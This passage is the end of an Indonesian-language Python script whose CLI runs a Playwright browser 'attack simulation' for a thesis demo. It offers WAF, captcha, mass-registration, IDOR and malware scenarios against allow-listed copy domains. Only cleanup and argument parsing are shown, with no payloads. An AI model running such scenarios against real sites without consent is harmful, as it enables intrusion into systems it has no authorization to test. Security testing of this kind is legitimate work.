        ctx.close()
        browser.close()
        pw.stop()
    tulis_ringkasan(hasil_dir, ts, dom, data)
    return 0


def main():
    p = argparse.ArgumentParser(description="Simulasi serangan browser untuk demo sidang (Playwright).")
    sub = p.add_subparsers(dest="perintah", required=True)

    def opsi(sp, uji=True):
        sp.add_argument("--sebagai", help="pengguna biasa yang menjalankan browser (bila login langsung root)")
        if uji:
            sp.add_argument("--domain", help="domain salinan (harus ada di salinan_domains)")
            sp.add_argument("--rekam", action="store_true", help="rekam video tiap skenario")
            sp.add_argument("--tampil", action="store_true", help="tampilkan jendela browser (tidak headless)")
            sp.add_argument("--jumlah", type=int, help="jumlah percobaan (daftar-massal/idor)")
            sp.add_argument("--ya", action="store_true", help="jangan tanya konfirmasi")

    sub.add_parser("pasang", help="pasang Playwright untuk pengguna biasa (bukan root)")
    opsi(sub.add_parser("cek", help="periksa kesiapan, tidak mengirim apa pun"), uji=False)
    for nama in ("waf", "captcha", "daftar-massal", "idor", "malware", "semua"):
        opsi(sub.add_parser(nama))
    args = p.parse_args()

    if args.perintah == "pasang":
        return cmd_pasang(args)
    if args.perintah == "cek":
        return cmd_cek(args)
    if os.geteuid() != 0:
        pastikan_playwright()
    urutan = {"semua": ["waf", "captcha", "daftar-massal", "idor", "malware"]}.get(
        args.perintah, [args.perintah])
    return jalankan(args, urutan)


if __name__ == "__main__":
    sys.exit(main())
